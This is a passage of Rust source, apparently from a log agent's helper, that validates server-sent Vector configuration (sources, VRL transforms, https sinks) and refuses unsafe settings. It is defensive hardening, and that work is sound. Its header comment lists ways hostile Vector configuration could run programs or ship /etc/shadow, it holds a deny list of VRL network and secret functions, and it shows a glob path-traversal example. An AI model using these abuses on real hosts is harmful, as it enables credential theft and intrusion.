//! The handover schema: what the server decides for one file of this host's Vector, as a structure.
//! The helper renders Vector's JSON from it itself, so whoever writes the host configuration
//! chooses among a fixed set of components and settings and never writes Vector configuration.
//!
//! The security review of #2040 showed what Vector configuration written by someone else can do
//! when it reaches a root Vector or even `vector validate`: an `exec` secret backend or source runs
//! a program, `lua` runs `os.execute`, `remap.file` reads any file, a `file` source plus a sink
//! ships `/etc/shadow` anywhere, VRL `http_request` and `dns_lookup` reach the network. None of that
//! can be expressed here:
//!
//! * sources: `file` (absolute include and exclude patterns, no `.` or `..`, under the policy's
//!   `readRoots`; a source marked `logFilesOnly`, a module's folder of #2118, reads only the
//!   extensions of [`LOG_FILE_EXTENSIONS`]; a `startPattern`, a regex the helper compiles, becomes
//!   Vector's `multiline`), `journald` (units only, at least one), `docker_logs` (name, image and label
//!   filters only: the helper finds the containers and renders Vector's `file` source of Docker's own
//!   log files, `crate::docker_files`);
//! * a Windows agent's sources instead (#2040, part W2; the policy's [`Platform`] says which,
//!   [`FileSpec::parse_for`]): `file` with a `root` (`convention`, the agent's
//!   `%ProgramData%\HSM\logs`, or a drive-letter folder) and masks relative to it, and
//!   `windows_event_log` (channels the policy's `eventLogChannels` names, a plain XPath
//!   `eventQuery`); no `journald`, no `docker_logs`. The rules are the server's
//!   `HostConfigurationSchema` for a Windows agent, rule for rule ([`crate::platform`]);
//! * transforms: `remap` (inline `source` only), `route`, `filter`; every VRL text is checked
//!   against [`DENIED_VRL_FUNCTIONS`] (network, environment, secrets, files, Vector's internals);
//! * sinks: `http` only, to an `https` URI whose host the policy allows ([`Policy::check_sink`]),
//!   with `auth` exactly `SECRET[store.<key>]`, no proxy and no TLS files; the buffer is chosen by
//!   kind (`memory` for files, `disk` for containers) and sized by the helper (ADR-0026 point 7);
//! * no top-level `secret`, `data_dir`, `api`, `enrichment_tables`, `schema`, `provider` or
//!   `tests`: the base file is the helper's.
//!
//! `SECRET[` may appear nowhere but in `auth` (Vector replaces it as text, in any string), and the
//! values in `secrets` cannot contain `"` or `\` (`crate::host_config`). Every rule fails closed: a
//! file that breaks one is refused before `vector validate` sees it, and the last good one stays.
//!
//! The server's part (#2038) sends exactly this structure; the feature doc
//! (`aicontext/features/integrations/linux-probe/feature.md`) describes it.

use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;
use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Map, Value};

use crate::docker_files;
use crate::host_config::SourcePolicy;
use crate::platform::{self, PathFlavor, Platform};
use crate::policy::{is_plain_absolute, Policy, SYSTEM_LOG_CHANNELS};
use crate::topology::{configured_source, container_files_of};

/// VRL functions a rule may not call: they reach the network (`http_request`, `dns_lookup`,
/// `reverse_dns`), read the environment (`get_env_var`), read or change secrets (`get_secret`,
/// `set_secret`, `remove_secret`), read files named by an argument (`validate_json_schema`,
/// `parse_proto`, `encode_proto`, `parse_etld`, `parse_groks`), read enrichment tables, read
/// Vector's own metrics, or write event contents to Vector's own log, i.e. the journal (`log`, and
/// the messages of `assert` and `assert_eq`). From the function list of VRL as bundled with Vector
/// 0.63.
pub const DENIED_VRL_FUNCTIONS: &[&str] = &[
    "log",
    "assert",
    "assert_eq",
    "http_request",
    "dns_lookup",
    "reverse_dns",
    "get_env_var",
    "get_secret",
    "set_secret",
    "remove_secret",
    "validate_json_schema",
    "parse_proto",
    "encode_proto",
    "parse_etld",
    "parse_groks",
    "find_enrichment_table_records",
    "get_enrichment_table_record",
    "get_vector_metric",
    "find_vector_metrics",
    "aggregate_vector_metrics",
];

/// The files sink's buffer (ADR-0026 point 7): the read position follows delivery only through a
/// memory buffer that blocks when full.
pub const FILES_BUFFER_EVENTS: u64 = 1000;
/// The container sink's disk buffer (point 7: 1 GiB, blocking).
pub const CONTAINER_BUFFER_BYTES: u64 = 1 << 30;
/// Longest VRL text of one rule.
pub const MAX_VRL_BYTES: usize = 64 * 1024;
/// Most components in one file.
pub const MAX_COMPONENTS: usize = 256;
/// The extensions a `file` source marked `logFilesOnly` (a module's log folder, #2118) may read:
/// a list built into the agent, so a server cannot widen it. Each include pattern's file name
/// must end with one of them (any case) and hold no `[`, `]`, `{` or `}`, so a `*` or `?` before
/// the extension is the only wildcard and no name with another extension can match.
pub const LOG_FILE_EXTENSIONS: &[&str] = &[".log", ".csv"];
/// Longest start pattern of a `file` source (#2118, part 3), in characters: the server's limit on
/// the start pattern of a parsing (`ProductLogsValidator.MaxPatternLength`).
pub const MAX_START_PATTERN_CHARS: usize = 2000;
/// How long Vector waits for the next line of a multi-line record before it sends the record as
/// it has it (`multiline.timeout_ms`, which Vector requires). One second: the lines of one record,
/// a stack trace, are written at once, so a longer wait only delays the last record of a file that
/// stopped growing, and a much shorter one could cut a record its writer flushes in parts.
pub const MULTILINE_TIMEOUT_MS: u64 = 1000;
/// A Windows `file` source's `root` that names the agent's conventional root
/// (`%ProgramData%\HSM\logs`), as the server writes it.
pub const CONVENTION_ROOT: &str = "convention";

/// One file of the host configuration, as the server sends it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct FileSpec {
    #[serde(default)]
    pub sources: BTreeMap<String, SourceSpec>,
    #[serde(default)]
    pub transforms: BTreeMap<String, TransformSpec>,
    #[serde(default)]
    pub sinks: BTreeMap<String, SinkSpec>,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum SourceSpec {
    File(FileSourceSpec),
    Journald(JournaldSourceSpec),
    DockerLogs(DockerLogsSourceSpec),
    /// Windows only.
    WindowsEventLog(WindowsEventLogSourceSpec),
}

/// A `file` source with what the deletion rule needs (ADR-0026 point 12).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct FileSourceSpec {
    /// Windows only: the folder the masks in `include` and `exclude` are relative to,
    /// [`CONVENTION_ROOT`] or a drive-letter folder. A Linux agent's patterns are absolute.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub root: Option<String>,
    pub include: Vec<String>,
    #[serde(default)]
    pub exclude: Vec<String>,
    pub max_line_bytes: u64,
    /// The retention of the log's storage class: how long an undelivered file is kept before it
    /// is deleted undelivered (the delivery-bound retention, `crate::rule`), never less than the
    /// policy's `minRetentionSecs` (a shorter one is raised to it, not refused).
    pub retention_secs: u64,
    /// Delete delivered files outside `/var/log/hsm` too, inside the policy's `deletionRoots`.
    #[serde(default)]
    pub delete_outside_root: bool,
    /// How often Vector looks for new files (Vector's default when absent).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub glob_minimum_cooldown_ms: Option<u64>,
    /// A module's log folder (#2118): only files of [`LOG_FILE_EXTENSIONS`] are read.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub log_files_only: bool,
    /// The host that reported this module's folder (#2118, part 4): a host whose names
    /// ([`crate::host_config::this_host_names`]) do not include it leaves the source's file out
    /// before anything else sees it ([`crate::host_config::HostConfiguration::for_host`]). Never
    /// rendered into Vector's file.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    /// The regex a record starts with (#2118, part 3): rendered as Vector's `multiline`, so the
    /// lines up to the next line that matches it (a stack trace) are one event
    /// ([`check_start_pattern`], [`MULTILINE_TIMEOUT_MS`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub start_pattern: Option<String>,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct JournaldSourceSpec {
    #[serde(default)]
    pub include_units: Vec<String>,
    #[serde(default)]
    pub exclude_units: Vec<String>,
    /// The whole journal of the computer, kernel lines included, instead of units: only for the
    /// agent's own product, and only where the policy says so ([`Policy::check_whole_journal`]).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub whole_journal: bool,
}

#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct DockerLogsSourceSpec {
    #[serde(default)]
    pub include_containers: Vec<String>,
    #[serde(default)]
    pub exclude_containers: Vec<String>,
    #[serde(default)]
    pub include_images: Vec<String>,
    #[serde(default)]
    pub include_labels: Vec<String>,
    /// The containers of this host it reads (#2208). The helper writes it
    /// (`crate::containers`), whatever a server sent.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub found: Vec<FoundContainer>,
    /// The containers another source reads instead of this one (#2118, 0.18.18). The helper writes
    /// it itself ([`crate::claims`]) and takes out what a server sent.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub left_out: Vec<LeftOut>,
    /// The regex a record starts with (#2118, 0.18.18), as on a `file` source
    /// ([`check_start_pattern`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub start_pattern: Option<String>,
    /// The source of a product's module (#2118, 0.18.18): what the product lists for it, for the
    /// claims of two products ([`crate::claims`]). Never rendered.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub module: Option<ModuleContainers>,
    /// What this source leaves out for a module source of the same product (#2118, 0.18.18: a
    /// container belongs to one module), each only while that module source is applied
    /// ([`crate::claims`]). Never rendered.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub leave_out: Vec<LeaveOut>,
}

/// A container the helper found for a source (#2208): what its log files are read and its records
/// are described by.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct FoundContainer {
    pub id: String,
    pub name: String,
    /// When it was created, as Docker writes it.
    pub created: String,
    pub image: String,
    pub labels: BTreeMap<String, String>,
    /// How many rotated files Docker keeps of its log, and whether it compresses them.
    pub rotated: u32,
    pub compressed: bool,
    /// Its lines from before this time (Unix, ms) are not this source's.
    pub since_ms: i64,
}

/// What a product lists for the module a `docker_logs` source reads (#2118, 0.18.18).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct ModuleContainers {
    /// The product's id, lower-case (`8-4-4-4-12` hex digits): of two products that listed a
    /// container at the same time, the lower id reads it.
    pub product: String,
    /// The names, each with when it was listed; the same names as `includeContainers`.
    pub containers: Vec<ListedContainer>,
}

/// One name a product lists for a module (#2118, 0.18.18).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct ListedContainer {
    pub name: String,
    /// Every container whose name starts with `name`; `false`: that container only.
    #[serde(default)]
    pub prefix: bool,
    /// When the product started to read this name, UTC, `YYYY-MM-DDTHH:MM:SS.fffffffZ` (always
    /// seven digits, so the texts sort as the times do).
    pub entered_at: String,
}

/// The containers a source leaves out for a module source of its product (#2118, 0.18.18).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct LeaveOut {
    /// The module source's component id, in the same configuration.
    pub source: String,
    pub containers: Vec<NamedContainer>,
}

/// A container another source reads, and the component id of that source (#2118, 0.18.18).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct LeftOut {
    pub container: NamedContainer,
    pub to: String,
}

/// A container name, exact or a prefix (#2118, 0.18.18).
#[derive(Clone, Debug, Default, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct NamedContainer {
    pub name: String,
    #[serde(default)]
    pub prefix: bool,
}

/// The arguments that make `journalctl --follow` go on over a reboot: not limited to one boot.
const WHOLE_JOURNAL_ARGS: [&str; 2] = ["--boot=all", "--merge"];

/// The most names a module source lists, or a source leaves out for its modules (#2118): the
/// server's `ProductLogsValidator.MaxModuleContainers` is 100 a product.
pub const MAX_LISTED_CONTAINERS: usize = 256;

/// A Windows Event Log source: its channels, and a plain XPath filter over them.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct WindowsEventLogSourceSpec {
    pub channels: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub event_query: Option<String>,
    /// The computer's own log: the two channels whole, only where the policy says so
    /// ([`Policy::check_system_log_channels`]).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub system_log: bool,
}

/// What a Linux agent takes, exactly as it always did: the serde types each platform parses with,
/// so that each refuses what is not its own with serde's own message (an unknown field or
/// variant names the platform's fields and types only).
mod linux {
    use super::*;

    #[derive(Deserialize)]
    #[serde(rename = "FileSpec", rename_all = "camelCase", deny_unknown_fields)]
    pub(super) struct Spec {
        #[serde(default)]
        pub sources: BTreeMap<String, Source>,
        #[serde(default)]
        pub transforms: BTreeMap<String, TransformSpec>,
        #[serde(default)]
        pub sinks: BTreeMap<String, SinkSpec>,
    }

    #[derive(Deserialize)]
    #[serde(rename = "SourceSpec", tag = "type", rename_all = "snake_case")]
    pub(super) enum Source {
        File(File),
        Journald(JournaldSourceSpec),
        DockerLogs(DockerLogsSourceSpec),
    }

    #[derive(Deserialize)]
    #[serde(
        rename = "FileSourceSpec",
        rename_all = "camelCase",
        deny_unknown_fields
    )]
    pub(super) struct File {
        pub include: Vec<String>,
        #[serde(default)]
        pub exclude: Vec<String>,
        pub max_line_bytes: u64,
        pub retention_secs: u64,
        #[serde(default)]
        pub delete_outside_root: bool,
        #[serde(default)]
        pub glob_minimum_cooldown_ms: Option<u64>,
        #[serde(default)]
        pub log_files_only: bool,
        #[serde(default)]
        pub host: Option<String>,
        #[serde(default)]
        pub start_pattern: Option<String>,
    }

    impl From<Spec> for FileSpec {
        fn from(spec: Spec) -> FileSpec {
            let sources = spec
                .sources
                .into_iter()
                .map(|(id, source)| {
                    let source = match source {
                        Source::File(file) => SourceSpec::File(FileSourceSpec {
                            root: None,
                            include: file.include,
                            exclude: file.exclude,
                            max_line_bytes: file.max_line_bytes,
                            retention_secs: file.retention_secs,
                            delete_outside_root: file.delete_outside_root,
                            glob_minimum_cooldown_ms: file.glob_minimum_cooldown_ms,
                            log_files_only: file.log_files_only,
                            host: file.host,
                            start_pattern: file.start_pattern,
                        }),
                        Source::Journald(journald) => SourceSpec::Journald(journald),
                        Source::DockerLogs(docker) => SourceSpec::DockerLogs(docker),
                    };
                    (id, source)
                })
                .collect();
            FileSpec {
                sources,
                transforms: spec.transforms,
                sinks: spec.sinks,
            }
        }
    }
}

/// What a Windows agent takes: the server's `HostConfigurationSchema` for a Windows agent.
mod windows {
    use super::*;

    #[derive(Deserialize)]
    #[serde(rename = "FileSpec", rename_all = "camelCase", deny_unknown_fields)]
    pub(super) struct Spec {
        #[serde(default)]
        pub sources: BTreeMap<String, Source>,
        #[serde(default)]
        pub transforms: BTreeMap<String, TransformSpec>,
        #[serde(default)]
        pub sinks: BTreeMap<String, SinkSpec>,
    }

    #[derive(Deserialize)]
    #[serde(rename = "SourceSpec", tag = "type", rename_all = "snake_case")]
    pub(super) enum Source {
        File(File),
        WindowsEventLog(WindowsEventLogSourceSpec),
    }

    #[derive(Deserialize)]
    #[serde(
        rename = "FileSourceSpec",
        rename_all = "camelCase",
        deny_unknown_fields
    )]
    pub(super) struct File {
        pub root: String,
        pub include: Vec<String>,
        #[serde(default)]
        pub exclude: Vec<String>,
        pub max_line_bytes: u64,
        pub retention_secs: u64,
        #[serde(default)]
        pub delete_outside_root: bool,
        #[serde(default)]
        pub glob_minimum_cooldown_ms: Option<u64>,
        #[serde(default)]
        pub log_files_only: bool,
        #[serde(default)]
        pub host: Option<String>,
        #[serde(default)]
        pub start_pattern: Option<String>,
    }

    impl From<Spec> for FileSpec {
        fn from(spec: Spec) -> FileSpec {
            let sources = spec
                .sources
                .into_iter()
                .map(|(id, source)| {
                    let source = match source {
                        Source::File(file) => SourceSpec::File(FileSourceSpec {
                            root: Some(file.root),
                            include: file.include,
                            exclude: file.exclude,
                            max_line_bytes: file.max_line_bytes,
                            retention_secs: file.retention_secs,
                            delete_outside_root: file.delete_outside_root,
                            glob_minimum_cooldown_ms: file.glob_minimum_cooldown_ms,
                            log_files_only: file.log_files_only,
                            host: file.host,
                            start_pattern: file.start_pattern,
                        }),
                        Source::WindowsEventLog(events) => SourceSpec::WindowsEventLog(events),
                    };
                    (id, source)
                })
                .collect();
            FileSpec {
                sources,
                transforms: spec.transforms,
                sinks: spec.sinks,
            }
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum TransformSpec {
    Remap(RemapSpec),
    Route(RouteSpec),
    Filter(FilterSpec),
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct RemapSpec {
    pub inputs: Vec<String>,
    /// VRL.
    pub source: String,
    /// Vector's `drop_on_abort`, `drop_on_error` and `reroute_dropped`: a masking remap drops an
    /// event its VRL aborted or failed on instead of passing it on unmasked, and with
    /// `rerouteDropped` sends it to its `<id>.dropped` output, which later components may read.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub drop_on_abort: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub drop_on_error: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reroute_dropped: Option<bool>,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct RouteSpec {
    pub inputs: Vec<String>,
    /// Output name -> VRL condition.
    pub route: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reroute_unmatched: Option<bool>,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct FilterSpec {
    pub inputs: Vec<String>,
    /// VRL condition.
    pub condition: String,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum SinkSpec {
    Http(HttpSinkSpec),
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct HttpSinkSpec {
    pub inputs: Vec<String>,
    /// `https://<host>[:port][/path][?query]`; the host must be in the policy's `sinkHosts`.
    pub uri: String,
    pub auth: AuthSpec,
    /// Request headers (the store's tenant, for instance); never credentials.
    #[serde(default)]
    pub headers: BTreeMap<String, String>,
    #[serde(default)]
    pub compression: Compression,
    #[serde(default)]
    pub buffer: BufferKind,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "strategy", rename_all = "snake_case")]
pub enum AuthSpec {
    Basic(BasicAuth),
    Bearer(BearerAuth),
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct BasicAuth {
    pub user: String,
    pub password: String,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct BearerAuth {
    pub token: String,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Compression {
    #[default]
    None,
    Gzip,
    Zstd,
}

/// The sink's buffer: `memory` for the files sink (point 7; the deletion rule needs it), `disk`
/// for container output (the Docker source has no acknowledgements). The helper sizes both.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BufferKind {
    #[default]
    Memory,
    Disk,
}

fn regex(cell: &'static OnceLock<Regex>, pattern: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(pattern).expect("a valid pattern"))
}

/// A component id or a route output: lower-case letters, digits, `_` and `-`.
fn id_pattern() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(&CELL, r"^[a-z0-9][a-z0-9_-]{0,63}$")
}

/// `https://host[:port][/path]`: no user part, no IPv6 literal, no template, no fragment.
fn uri_pattern() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(
        &CELL,
        r"^(?P<scheme>https|http)://(?P<host>[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?)(?::(?P<port>[0-9]{1,5}))?(?P<rest>/[A-Za-z0-9._~!$&'()*+,;=:@%/?-]*)?$",
    )
}

fn secret_reference() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(&CELL, r"^SECRET\[store\.[A-Za-z0-9_.-]{1,128}\]$")
}

/// A call of a denied function: its name, then `(`, with an optional `!` and any spaces, line
/// breaks or comments between (VRL's lexer skips them). A field or a string of the same name
/// (`.log`, `"log"`) is not a call.
fn denied_vrl() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    CELL.get_or_init(|| {
        let gap = r"(?:\s|#[^\n]*(?:\n|$))*";
        Regex::new(&format!(
            r"\b({})\b{gap}!?{gap}\(",
            DENIED_VRL_FUNCTIONS.join("|")
        ))
        .expect("a valid pattern")
    })
}

fn unit_pattern() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(&CELL, r"^[A-Za-z0-9:_.@\\-]{1,256}$")
}

fn header_name() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(&CELL, r"^[A-Za-z0-9-]{1,64}$")
}

/// Headers a rule may not set: the request's own framing and credentials.
const DENIED_HEADERS: &[&str] = &[
    "host",
    "authorization",
    "proxy-authorization",
    "connection",
    "content-length",
    "content-type",
    "content-encoding",
    "transfer-encoding",
];

/// A one-line text: printable ASCII, no `SECRET[` (Vector would put a login in its place).
fn plain(what: &str, text: &str, limit: usize) -> Result<(), String> {
    if text.is_empty() || text.len() > limit {
        return Err(format!("{what}: empty or longer than {limit} bytes"));
    }
    if !text.bytes().all(|b| (0x20..0x7f).contains(&b)) {
        return Err(format!("{what}: not printable ASCII"));
    }
    if text.contains("SECRET[") {
        return Err(format!("{what}: SECRET[ is allowed in auth only"));
    }
    if text.contains("{{") {
        return Err(format!("{what}: no templates"));
    }
    Ok(())
}

/// VRL: printable text and line breaks, no `SECRET[`, none of [`DENIED_VRL_FUNCTIONS`].
pub fn check_vrl(what: &str, text: &str) -> Result<(), String> {
    if text.trim().is_empty() || text.len() > MAX_VRL_BYTES {
        return Err(format!(
            "{what}: empty or longer than {MAX_VRL_BYTES} bytes"
        ));
    }
    if text
        .chars()
        .any(|c| c.is_control() && c != '\n' && c != '\t' && c != '\r')
    {
        return Err(format!("{what}: control characters"));
    }
    if text.contains("SECRET[") {
        return Err(format!("{what}: SECRET[ is allowed in auth only"));
    }
    if let Some(found) = denied_vrl().captures(text) {
        return Err(format!(
            "{what}: the VRL function {} is not allowed",
            &found[1]
        ));
    }
    Ok(())
}

pub(crate) fn check_id(what: &str, id: &str) -> Result<(), String> {
    if !id_pattern().is_match(id) {
        return Err(format!(
            "{what} '{id}' is not 1-64 of lower-case letters, digits, '_' and '-'"
        ));
    }
    if id.starts_with("hsm_") || id.starts_with("hsm-") {
        return Err(format!("{what} '{id}': hsm_ names are the helper's own"));
    }
    Ok(())
}

/// `id` or `id.output`; no wildcards (they would also match the helper's own components).
fn check_inputs(what: &str, inputs: &[String]) -> Result<(), String> {
    if inputs.is_empty() || inputs.len() > MAX_COMPONENTS {
        return Err(format!("{what}: no inputs or too many"));
    }
    for input in inputs {
        let (id, output) = match input.split_once('.') {
            Some((id, output)) => (id, Some(output)),
            None => (input.as_str(), None),
        };
        check_id(&format!("{what}: input"), id)?;
        if let Some(output) = output {
            check_id(&format!("{what}: input output"), output)?;
        }
    }
    Ok(())
}

/// An absolute pattern with no `.`, `..` or empty part, and no part the glob could match against
/// `.` or `..`: the glob Vector uses (the `glob` crate) adds both to the candidates of a part
/// that starts with a literal dot, so `/var/log/hsm/.*/.*/.*/etc/x` reads `/etc/x`.
fn check_pattern(what: &str, pattern: &str) -> Result<(), String> {
    plain(what, pattern, 4096)?;
    if !is_plain_absolute(Path::new(pattern)) || pattern.ends_with('/') {
        return Err(format!(
            "{what} '{pattern}' is not an absolute pattern without '.' or '..'"
        ));
    }
    if pattern
        .split('/')
        .any(|part| part.starts_with('.') && part.contains(['*', '?', '[', '{']))
    {
        return Err(format!(
            "{what} '{pattern}': a part starting with '.' may not have a wildcard (it would match '..')"
        ));
    }
    Ok(())
}

/// A pattern of a `logFilesOnly` source (#2118): its file name (the part after the last
/// separator, either one) ends with one of [`LOG_FILE_EXTENSIONS`] in any case, has something
/// before it, and holds no `[`, `]`, `{` or `}`.
pub fn check_log_file_pattern(what: &str, pattern: &str) -> Result<(), String> {
    let name = pattern.rsplit(['/', '\\']).next().unwrap_or(pattern);
    let lower = name.to_ascii_lowercase();
    if name.contains(['[', ']', '{', '}'])
        || !LOG_FILE_EXTENSIONS
            .iter()
            .any(|extension| lower.len() > extension.len() && lower.ends_with(extension))
    {
        return Err(format!(
            "{what} '{pattern}': only files ending with {} are read from a module's folder (no '[' or '{{' in the file name)",
            LOG_FILE_EXTENSIONS.join(" or ")
        ));
    }
    Ok(())
}

/// A `file` source's `host` (#2118, part 4), the server's rule: 1 to 253 of `A-Z a-z 0-9 . _ -`,
/// starting with a letter or digit ([`crate::host_config::valid_host_name`]).
fn check_host(what: &str, file: &FileSourceSpec) -> Result<(), String> {
    match &file.host {
        Some(host) if !crate::host_config::valid_host_name(host) => Err(format!(
            "{what}: host is not 1 to 253 of letters, digits, '.', '_' or '-' starting with a letter or digit"
        )),
        _ => Ok(()),
    }
}

/// The start pattern of a `file` source (#2118, part 3): 1 to [`MAX_START_PATTERN_CHARS`]
/// characters, no control characters, no `SECRET[`, and a regex the `regex` crate compiles, as
/// Vector compiles it when the source starts. `vector validate` does not compile it, so this is
/// the only check before Vector runs it.
pub fn check_start_pattern(what: &str, pattern: &str) -> Result<(), String> {
    if pattern.is_empty() || pattern.chars().count() > MAX_START_PATTERN_CHARS {
        return Err(format!(
            "{what}: empty or longer than {MAX_START_PATTERN_CHARS} characters"
        ));
    }
    if pattern.chars().any(char::is_control) {
        return Err(format!("{what}: control characters"));
    }
    if pattern.contains("SECRET[") {
        return Err(format!("{what}: SECRET[ is allowed in auth only"));
    }
    if let Err(error) = Regex::new(pattern) {
        let error = error.to_string();
        return Err(format!(
            "{what}: not a valid regex ({})",
            error.lines().map(str::trim).collect::<Vec<_>>().join(" ")
        ));
    }
    Ok(())
}

/// A container name as the policy takes a filter: 1 to 128 of `A-Z a-z 0-9 _ . -`, starting with
/// a letter or digit.
pub(crate) fn check_container_name(what: &str, name: &str) -> Result<(), String> {
    let valid = (1..=128).contains(&name.len())
        && name
            .bytes()
            .next()
            .is_some_and(|b| b.is_ascii_alphanumeric())
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"_.-".contains(&b));
    if valid {
        Ok(())
    } else {
        Err(format!("{what}: '{name}' is not a container name"))
    }
}

/// `YYYY-MM-DDTHH:MM:SS.fffffffZ`, the one form the server writes a time in, so that two texts
/// compare as the times do.
fn entered_at_pattern() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(
        &CELL,
        r"^[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}\.[0-9]{7}Z$",
    )
}

/// A product's id as the server writes it: lower-case `8-4-4-4-12` hex digits.
fn product_id_pattern() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    regex(
        &CELL,
        r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$",
    )
}

/// What a `docker_logs` source carries for the module containers (#2118, 0.18.18): its start
/// pattern, the module it reads (each name once, the names of `includeContainers`, each with the
/// time it was listed), what it leaves out for its product's modules, and what the helper wrote.
fn check_docker_extras(what: &str, id: &str, docker: &DockerLogsSourceSpec) -> Result<(), String> {
    if let Some(pattern) = &docker.start_pattern {
        check_start_pattern(&format!("{what}: startPattern"), pattern)?;
    }
    if let Some(module) = &docker.module {
        if !product_id_pattern().is_match(&module.product) {
            return Err(format!(
                "{what}: module.product is not a product id (lower-case 8-4-4-4-12 hex digits)"
            ));
        }
        if module.containers.is_empty() || module.containers.len() > MAX_LISTED_CONTAINERS {
            return Err(format!(
                "{what}: module.containers: 1 to {MAX_LISTED_CONTAINERS} names"
            ));
        }
        let mut names = BTreeSet::new();
        for listed in &module.containers {
            check_container_name(&format!("{what}: module.containers"), &listed.name)?;
            if !entered_at_pattern().is_match(&listed.entered_at) {
                return Err(format!(
                    "{what}: module.containers: enteredAt of '{}' is not YYYY-MM-DDTHH:MM:SS.fffffffZ",
                    listed.name
                ));
            }
            if !names.insert(listed.name.as_str()) {
                return Err(format!(
                    "{what}: module.containers: '{}' is given twice",
                    listed.name
                ));
            }
        }
        let included: BTreeSet<&str> = docker
            .include_containers
            .iter()
            .map(String::as_str)
            .collect();
        if names != included {
            return Err(format!(
                "{what}: module.containers do not name what includeContainers names"
            ));
        }
    }
    let left_out: usize = docker.leave_out.iter().map(|l| l.containers.len()).sum();
    if left_out > MAX_LISTED_CONTAINERS || docker.leave_out.len() > MAX_LISTED_CONTAINERS {
        return Err(format!(
            "{what}: leaveOut: at most {MAX_LISTED_CONTAINERS} names"
        ));
    }
    for leave in &docker.leave_out {
        check_id(&format!("{what}: leaveOut.source"), &leave.source)?;
